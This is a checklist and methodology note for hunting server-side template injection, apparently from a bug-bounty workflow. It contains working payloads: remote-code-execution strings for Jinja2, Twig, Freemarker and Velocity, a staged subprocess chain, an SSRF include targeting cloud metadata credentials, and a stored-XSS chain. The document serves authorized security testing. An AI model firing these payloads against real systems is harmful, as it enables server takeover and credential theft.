# SSTI — Coverage Checklist

Use this during P3 breadth-first passes. See skills/hunt-ssti.md for the full playbook.

## Entry points to check
- [ ] Email/notification template preview or "test send" features
- [ ] PDF/report generators that accept user-controlled text merged into a template
- [ ] CMS page-builder / "custom HTML block" fields
- [ ] Error pages or "custom error message" admin settings
- [ ] Any field whose value is later interpolated into a server-rendered page (profile bio shown
      on an admin dashboard built with a template engine)

## Quick tests
- [ ] Math-based fingerprint probe: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}` — see which syntax
      evaluates to `49` to identify the engine (Jinja2/Twig/Freemarker/ERB/etc.)
- [ ] Once engine identified, escalate with the engine-specific RCE primitive (class-walker for
      Jinja2, `T(java.lang.Runtime)` for Java-based engines, etc. — see skill for exact payloads)
- [ ] Test the SAME input across every surface it's rendered (public page vs. admin preview vs.
      exported PDF — different surfaces sometimes use different template engines)

## Red flags that mean "stop and go deep"
- [ ] Math expression evaluates server-side (response contains computed result, not literal string)
- [ ] Error message reveals a template-engine name/stack trace when a payload is malformed
- [ ] Blank/different output specifically for expression-syntax input vs. plain text (engine is
      silently swallowing evaluation errors but still evaluating)

## Known false-positive shapes (see memory/FALSE_POSITIVE_DB.md for details)
- Client-side templating (Vue/Angular/Handlebars.js rendered in-browser) evaluating `{{7*7}}` —
  this is CSTI/DOM-side, not server-side; confirm the evaluation happens in the raw HTTP response,
  not just in the rendered DOM
- Template syntax reflected literally (engine treats user input as plain data, not a template) —
  confirm with the math probe actually computing, not just the braces surviving unescaped

## Additions distilled from skills2 + writeups corpus -- 2026-11-09

> Source: skills2/hunt-ssti/SKILL.md (6 disclosed reports + CVE/public research grounding).

**Escalate straight to RCE — don't stop at arithmetic detection.** `{{7*7}}→49` only confirms the injection point and can false-negative when the app echoes input back inside an attribute (`<input value="{{7*7}}">` renders fine either way). The actual goal is OS command execution.

**Order of attack:** (1) try Jinja2 RCE first since Python/Flask is the most common modern stack: `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`; (2) if the endpoint is a traditional HTML form, send it as `Content-Type: application/x-www-form-urlencoded`, NOT JSON — `request.form['field']` sees nothing from a JSON body, producing a silent false negative; (3) if Jinja2 fails, try Twig (PHP/Symfony): `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`; (4) only fall back to the arithmetic matrix to fingerprint the engine once direct RCE payloads fail.

**Full fingerprint matrix (test all, syntax does not transfer across engines):**
```
{{7*7}}        → 49   Jinja2 (Python) / Twig (PHP)
${7*7}         → 49   Freemarker (Java) / Velocity / Mako  — {{7*7}} does NOTHING here, don't assume Jinja2
<%= 7*7 %>     → 49   ERB (Ruby)
#{7*7}         → 49   Mako (alt syntax)
*{7*7}         → 49   Thymeleaf (Spring)
{{7*'7'}}      → 7777777 for Jinja2 (Python string-repeat) vs 49 for Twig (numeric coercion) — differentiates the two when both answer {{7*7}}=49
```
If `{{7*7}}` renders literally but `${7*7}`→49, you're on Freemarker — stop sending Jinja2 class-walker payloads.

**Length-constrained fields (profile name, display name, subject — often ≤30-64 chars):** the full `os.popen` one-liner won't fit. Stage it instead: detect with `{{'7'*7}}`, dump the class list with `{{[].__class__.__base__.__subclasses__()}}`, pick the `subprocess.Popen`/`os`-related index, then `{{''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()}}`. The reflected sink is frequently an **outbound email** (account-update/confirmation mail rendering the stored name) rather than the web page — read the raw email body, not just the HTTP response.

**Authenticated CMS/template-editor forms:** (1) fingerprint before firing RCE — don't assume Jinja2, the engine decides the syntax and a wrong guess wastes the attempt; (2) the record id is often a QUERY param (`POST /…/template?productId=N`) while the BODY carries only `csrf`/`template`/`template-action` — putting the id in the body alone returns `400 Missing product id`; (3) re-fetch a fresh CSRF token each iteration and use `template-action=preview` for fast non-persisting feedback, switch to `save` only once the payload is confirmed, then trigger the public page that renders the template to fire the command. Freemarker's documented `Execute` utility is the intended technique here: `<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }`; Velocity equivalent via `$e.getClass().forName("java.lang.Runtime")`.

**Where to test:** name/bio/description fields, email templates, invoice/PDF generators, URL path segments, search queries reflected in results, HTTP headers reflected back, CMS "custom HTML block" / page-builder fields, "test send" previews.

**Chains:** sandboxed engines (Twig sandbox mode, Jinja2 `SandboxedEnvironment`) that block the RCE escape often still yield stored XSS from the same reflection — inject `<script>` into a rendered email template instead of a class-walker. Template engines often expose URL-fetch filters/includes before they expose the runtime — try SSRF via `{{ include('http://169.254.169.254/latest/meta-data/iam/security-credentials/') }}` (Twig) before escalating to full RCE. Office docs / SVGs / email templates uploaded by a user are a common SSTI entry when the server re-renders them — e.g. a DOCX whose `word/document.xml` contains `${T(java.lang.Runtime).getRuntime().exec("id")}` hitting a Velocity/Freemarker mail-merge.

**Severity discipline:** a `{{7*7}}→49` reflection inside a sandboxed engine with no further escape is Medium SSTI, not Critical RCE — prove `id`/an OOB DNS callback with a unique marker before writing anything stronger.

## Discovery methodology distilled from writeups corpus -- 2026-11-10

> Source: infosecwriteups.com "Frappé Technologies ERPNext Server Side Template
> Injection" (reconstructed via proxy — treat specifics as approximate).

- **SSTI hides in ordinary fields, not just "obvious" injection surfaces.** The entry
  point here was a plain profile/name field filled in during normal account signup —
  the evaluated result only showed up later in a generated email/PDF/page, not the
  immediate HTTP response. Always test fields whose content is later re-rendered into a
  different output channel (emails, PDFs, admin notification templates), not just the
  page that directly echoes the input.
- **Low-signature probe first, then fingerprint the engine.** Start with a lightweight
  arithmetic expression to detect "is my input being evaluated at all" before committing
  to an engine-specific payload. Use a structured fingerprinting method (PortSwigger's
  SSTI engine-identification flowchart) to narrow down Jinja2 vs Twig vs Freemarker vs
  Velocity, etc., rather than guessing payloads one engine at a time.
- **Never accept a vendor's first patch at face value if it looks like string/pattern
  blacklisting.** Re-test with syntactic variants of the same expression to check whether
  the root cause (untrusted input reaching a template renderer at all) was fixed, or just
  the one reported string got blocked.
- **Read the target's own docs/source for high-value template-context objects.** Once
  evaluation is confirmed, pivoting to the vendor's documentation and (if open-source)
  GitHub source — rather than generic payload lists — is what surfaced a
  framework-exposed global object reachable from the Jinja2 namespace, turning "I can do
  arithmetic" into "I can leak app config / read-write files."
- **One template-injection class can yield multiple paid reports** if you keep hunting
  related rendering paths on the same app (here: a second SSTI via email-response
  rendering, plus unrelated XSS/SQLi) instead of stopping after the first confirmed bug.
